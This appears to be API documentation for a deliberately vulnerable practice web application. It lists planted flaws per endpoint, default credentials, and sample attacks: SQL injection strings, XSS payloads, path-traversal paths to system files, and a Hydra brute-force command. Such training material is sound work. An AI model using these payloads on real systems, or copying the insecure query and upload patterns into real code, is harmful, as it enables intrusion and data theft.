# API Documentation for Vulnerable Practice Site

## Available Endpoints

### GET /
- Description: Main landing page
- Purpose: Provides navigation to all vulnerable sections

### GET /login
- Description: Login page
- Vulnerabilities: 
  - Weak rate limiting (for Hydra brute force)
  - SQL injection in login query

### POST /login
- Parameters: username, password
- Vulnerabilities:
  - SQL injection in authentication query
  - No rate limiting for brute force attacks

### GET /register
- Description: User registration page
- Vulnerabilities:
  - Potential SQL injection in insertion

### POST /register
- Parameters: username, password, email
- Vulnerabilities:
  - SQL injection in email parameter

### GET /posts
- Description: Display all blog posts
- Purpose: Shows all posts in the database

### GET /search
- Description: Search form page
- Purpose: Frontend for search functionality

### GET /search-results
- Parameter: query
- Vulnerabilities:
  - Direct SQL injection in WHERE clause
  - Detailed error messages reveal database structure
- Example vulnerable query: `title LIKE '%${query}%'`

### POST /api/search
- Content-Type: application/json
- Body: {"query": "search_term"}
- Vulnerabilities:
  - SQL injection in JSON API endpoint

### GET /xss
- Description: XSS demonstration page
- Purpose: Shows reflected XSS vulnerability

### POST /xss-result
- Parameter: name
- Vulnerabilities:
  - Direct output of user input without sanitization
  - Stored XSS potential

### GET /upload
- Description: File upload interface
- Vulnerabilities:
  - No file type validation
  - Files saved in accessible location
  - Potential for executable file upload

### POST /upload
- Parameter: file (multipart/form-data)
- Vulnerabilities:
  - No file type, size, or content validation
  - Predictable file paths

### GET /view-file
- Parameter: filename
- Vulnerabilities:
  - Directory traversal (path traversal)
  - Potential to read system files
  - Example: `../../../etc/passwd`

### GET /admin
- Description: Admin panel
- Vulnerabilities:
  - Authentication bypass possible
  - Session manipulation

### GET /dashboard
- Description: User dashboard (requires login)
- Purpose: Protected resource

### GET /logout
- Description: Destroy session

## Known User Accounts
- ID: 1, Username: admin, Password: admin123, Role: admin
- ID: 2, Username: user1, Password: password123, Role: user
- ID: 3, Username: hacker, Password: hackme, Role: user

## Common Attack Examples

### SQL Injection
- `1' UNION SELECT 1,group_concat(table_name),3,4 FROM information_schema.tables WHERE table_schema=database()-- -`
- `1' OR '1'='1`

### XSS Payloads
- `<script>alert('XSS')</script>`
- `<img src=x onerror=alert('XSS')>`

### Directory Traversal
- `../../../etc/passwd`
- `../../../../windows/system32/drivers/etc/hosts`

### Hydra Command Example
- `hydra -l admin -P wordlist.txt -s PORT -f http-form-post "/login:username=^USER^&password=^PASS^:Invalid" TARGET_IP`

## Database Schema

### users table
- id (INTEGER PRIMARY KEY)
- username (TEXT UNIQUE)
- password (TEXT)
- email (TEXT)
- role (TEXT DEFAULT 'user')

### posts table
- id (INTEGER PRIMARY KEY)
- title (TEXT)
- content (TEXT)
- author (TEXT)

## Security Issues by Design

1. **No Input Validation**: Parameters are directly used in queries
2. **Detailed Error Messages**: Reveals database structure
3. **Weak Session Management**: Predictable session handling
4. **No Rate Limiting**: Allows brute force attacks
5. **File Upload Issues**: No validation on type/content
6. **Path Traversal**: Direct file access without sanitization
7. **SQL Queries**: Direct string concatenation instead of parameterized queries